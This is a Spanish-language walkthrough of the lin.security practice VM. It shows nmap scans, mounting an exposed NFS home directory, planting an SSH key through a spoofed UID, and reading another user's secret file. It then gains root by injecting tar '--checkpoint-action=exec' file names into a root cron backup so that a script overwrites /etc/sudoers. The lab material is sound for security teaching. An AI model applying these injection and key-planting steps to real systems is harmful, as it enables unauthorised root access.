Con un primer escaneo de puertos, vemos que tiene abierto el NFS:

	root@kali:~# nmap -p- 172.31.255.140
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-04 21:41 CET
	Nmap scan report for 172.31.255.140
	Host is up (0.00038s latency).
	Not shown: 65528 closed ports
	PORT      STATE SERVICE
	22/tcp    open  ssh
	111/tcp   open  rpcbind
	2049/tcp  open  nfs
	37085/tcp open  unknown
	37665/tcp open  unknown
	41349/tcp open  unknown
	46055/tcp open  unknown
	MAC Address: 08:00:27:D8:9F:D6 (Oracle VirtualBox virtual NIC)


	root@kali:~# nmap -A 172.31.255.140 
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-04 21:41 CET
	Nmap scan report for 172.31.255.140
	Host is up (0.00065s latency).
	Not shown: 997 closed ports
	PORT     STATE SERVICE VERSION
	22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
	| ssh-hostkey: 
	|   2048 7a:9b:b9:32:6f:95:77:10:c0:a0:80:35:34:b1:c0:00 (RSA)
	|   256 24:0c:7a:82:78:18:2d:66:46:3b:1a:36:22:06:e1:a1 (ECDSA)             
	|_  256 b9:15:59:78:85:78:9e:a5:e6:16:f6:cf:96:2d:1d:36 (ED25519)           
	111/tcp  open  rpcbind 2-4 (RPC #100000)                                    
	| rpcinfo:                                                                  
	|   program version   port/proto  service                                   
	|   100000  2,3,4        111/tcp  rpcbind                                   
	|   100000  2,3,4        111/udp  rpcbind                                   
	|   100003  3           2049/udp  nfs                                       
	|   100003  3,4         2049/tcp  nfs                                       
	|   100005  1,2,3      46055/tcp  mountd                                    
	|   100005  1,2,3      48144/udp  mountd                                    
	|   100021  1,3,4      41349/tcp  nlockmgr                                  
	|   100021  1,3,4      57911/udp  nlockmgr                                  
	|   100227  3           2049/tcp  nfs_acl                                   
	|_  100227  3           2049/udp  nfs_acl                                   
	2049/tcp open  nfs_acl 3 (RPC #100227)
	MAC Address: 08:00:27:D8:9F:D6 (Oracle VirtualBox virtual NIC)
	Device type: general purpose
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.65 ms 172.31.255.140

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 8.29 seconds

Si listamos los directorios del NFS:

	root@kali:~# showmount -e 172.31.255.140
	Export list for 172.31.255.140:
	/home/peter *

Tambien podemos utilizar metaexploit:

	msf auxiliary(scanner/nfs/nfsmount) > use auxiliary/scanner/nfs/nfsmount
	msf auxiliary(scanner/nfs/nfsmount) > set RHOSTS 172.31.255.140
	RHOSTS => 172.31.255.140
	msf auxiliary(scanner/nfs/nfsmount) > exploit

	[+] 172.31.255.140:111    - 172.31.255.140 NFS Export: /home/peter [*]
	[*] Scanned 1 of 1 hosts (100% complete)
	[*] Auxiliary module execution completed

Montamos la unidad NFS:

	root@kali:/mnt# mount -t nfs 172.31.255.140:/ /mnt/ -o nolock

Si listamos el directorio montado podemos ver el UID y el GID:

	root@kali:/mnt/home/peter/.local# ls -liath
	total 12K
	264039 drwxr-xr-x 5 1001 1005 4,0K jul 10 21:49 ..
	264068 drwxrwxr-x 3 1001 1005 4,0K jul 10 10:03 .
	264069 drwx------ 3 1001 1005 4,0K jul 10 10:03 share

Vamos a crear el usuario peter y el grupo test para tener los mismos UID y GUID:

	addgroup test --gid 1005
	adduser peter --uid 1001 --gid 1005

Ahora con el usuario peter vamos a añadir nuestra llave SSH:

	peter@kali:/mnt/home/peter$ mkdir .ssh
	echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCnmdGw5W/5YU/e5R7/dB1xizZgCPVTCGMxgqo+tSxLBWAENTAcsTGVK8bcckqRtHRW4SLtKgDhSqSj8J+F7Hb7y7h4R8H1DItKU8v6AchIK11raI/0U4cVks6qvwviSk8YaYsiViXSwuTTw3EAqXlS88..." > /mnt/home/peter/.ssh/authorized_keys

Ahora accedemos por SSH:

	root@kali:~# ssh peter@172.31.255.140
	The authenticity of host '172.31.255.140 (172.31.255.140)' can't be established.
	ECDSA key fingerprint is SHA256:I+wq8xJMlaf4EveLeaB70dPi9oP2lx9jUOcJ2Cx9ngQ.
	Are you sure you want to continue connecting (yes/no)? yes
	Warning: Permanently added '172.31.255.140' (ECDSA) to the list of known hosts.

	██╗     ██╗███╗   ██╗   ███████╗███████╗ ██████╗██╗   ██╗██████╗ ██╗████████╗██╗   ██╗
	██║     ██║████╗  ██║   ██╔════╝██╔════╝██╔════╝██║   ██║██╔══██╗██║╚══██╔══╝╚██╗ ██╔╝
	██║     ██║██╔██╗ ██║   ███████╗█████╗  ██║     ██║   ██║██████╔╝██║   ██║    ╚████╔╝ 
	██║     ██║██║╚██╗██║   ╚════██║██╔══╝  ██║     ██║   ██║██╔══██╗██║   ██║     ╚██╔╝  
	███████╗██║██║ ╚████║██╗███████║███████╗╚██████╗╚██████╔╝██║  ██║██║   ██║      ██║   
	╚══════╝╚═╝╚═╝  ╚═══╝╚═╝╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝   ╚═╝      ╚═╝  
	Welcome to lin.security | https://in.security | version 1.0

	peter@linsecurity:~$ 

Revisamos los permisos de sudo:

	peter@linsecurity:~$ sudo -l
	Matching Defaults entries for peter on linsecurity:
	    env_reset, mail_badpass,
	    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

	User peter may run the following commands on linsecurity:
	    (ALL) NOPASSWD: /usr/bin/strace

Dentro de la carpeta del usuario susan encontramos un .secret:

	peter@linsecurity:/home$ cat susan/.secret 
	MySuperS3cretValue!

No encontramos ningún archivo con permisos SUID sospechoso:

	peter@linsecurity:~$ find / -perm -u=s -type f 2>/dev/null
	/snap/core/4917/bin/mount
	/snap/core/4917/bin/ping
	/snap/core/4917/bin/ping6
	/snap/core/4917/bin/su
	/snap/core/4917/bin/umount
	/snap/core/4917/usr/bin/chfn
	/snap/core/4917/usr/bin/chsh
	/snap/core/4917/usr/bin/gpasswd
	/snap/core/4917/usr/bin/newgrp
	/snap/core/4917/usr/bin/passwd
	/snap/core/4917/usr/bin/sudo
	/snap/core/4917/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/snap/core/4917/usr/lib/openssh/ssh-keysign
	/snap/core/4917/usr/lib/snapd/snap-confine
	/snap/core/4917/usr/sbin/pppd
	/snap/core/5897/bin/mount
	/snap/core/5897/bin/ping
	/snap/core/5897/bin/ping6
	/snap/core/5897/bin/su
	/snap/core/5897/bin/umount
	/snap/core/5897/usr/bin/chfn
	/snap/core/5897/usr/bin/chsh
	/snap/core/5897/usr/bin/gpasswd
	/snap/core/5897/usr/bin/newgrp
	/snap/core/5897/usr/bin/passwd
	/snap/core/5897/usr/bin/sudo
	/snap/core/5897/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/snap/core/5897/usr/lib/openssh/ssh-keysign
	/snap/core/5897/usr/lib/snapd/snap-confine
	/snap/core/5897/usr/sbin/pppd
	/snap/core/4486/bin/mount
	/snap/core/4486/bin/ping
	/snap/core/4486/bin/ping6
	/snap/core/4486/bin/su
	/snap/core/4486/bin/umount
	/snap/core/4486/usr/bin/chfn
	/snap/core/4486/usr/bin/chsh
	/snap/core/4486/usr/bin/gpasswd
	/snap/core/4486/usr/bin/newgrp
	/snap/core/4486/usr/bin/passwd
	/snap/core/4486/usr/bin/sudo
	/snap/core/4486/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/snap/core/4486/usr/lib/openssh/ssh-keysign
	/snap/core/4486/usr/lib/snapd/snap-confine
	/snap/core/4486/usr/sbin/pppd
	/bin/ping
	/bin/fusermount
	/bin/umount
	/bin/ntfs-3g
	/bin/su
	/bin/mount
	/usr/bin/pkexec
	/usr/bin/netkit-rlogin
	/usr/bin/xxd
	/usr/bin/newgidmap
	/usr/bin/newgrp
	/usr/bin/sudo
	/usr/bin/netkit-rcp
	/usr/bin/chfn
	/usr/bin/at
	/usr/bin/gpasswd
	/usr/bin/chsh
	/usr/bin/traceroute6.iputils
	/usr/bin/newuidmap
	/usr/bin/netkit-rsh
	/usr/bin/taskset
	/usr/bin/passwd
	/usr/lib/eject/dmcrypt-get-device
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
	/usr/lib/openssh/ssh-keysign
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/snapd/snap-confine
	/sbin/mount.nfs


Si revisamos el crontab, vemos que se realiza cada minuto un backup de los directorios dentro de /home:

	peter@linsecurity:/home/bob$ cat /etc/crontab 
	# /etc/crontab: system-wide crontab
	# Unlike any other crontab you don't have to run the `crontab'
	# command to install the new version when you edit this file
	# and files in /etc/cron.d. These files also have username fields,
	# that none of the other crontabs do.

	SHELL=/bin/sh
	PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

	# m h dom mon dow user  command
	17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
	25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
	47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
	52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
	*/1 *   * * *   root    /etc/cron.daily/backup

Y el script backup:

	peter@linsecurity:~$ cat /etc/cron.daily/backup
	#!/bin/bash
	for i in $(ls /home); do cd /home/$i && /bin/tar -zcf /etc/backups/home-$i.tgz *; done

Ahora lo que vamos a hacer, es crear un script en nuestra home en el que le daremos permisos de sudo a nuestro usuario:

	echo 'echo "peter ALL=(root) NOPASSWD: ALL" > /etc/sudoers' > test.sh
	chmod +x test.sh 

Con el parámetro checkpoint de tar, especificamos que queremos ejecutar el script:

	echo "" > "--checkpoint-action=exec=sh test.sh"
	echo "" > --checkpoint=1
	tar cf archive.tar *

Esperamos un minuto y ejecutamos "sudo su":

	peter@linsecurity:/tmp/susan$ sudo su
	root@linsecurity:/tmp/susan#

Verificamos el fichero sudoers:

	root@linsecurity:/tmp/susan# cat /etc/sudoers
	peter ALL=(root) NOPASSWD: ALL

Mas información sobre los checkpoint:

* https://www.gnu.org/software/tar/manual/html_section/tar_26.html
* https://www.hackingarticles.in/linux-privilege-escalation-by-exploiting-cron-jobs/

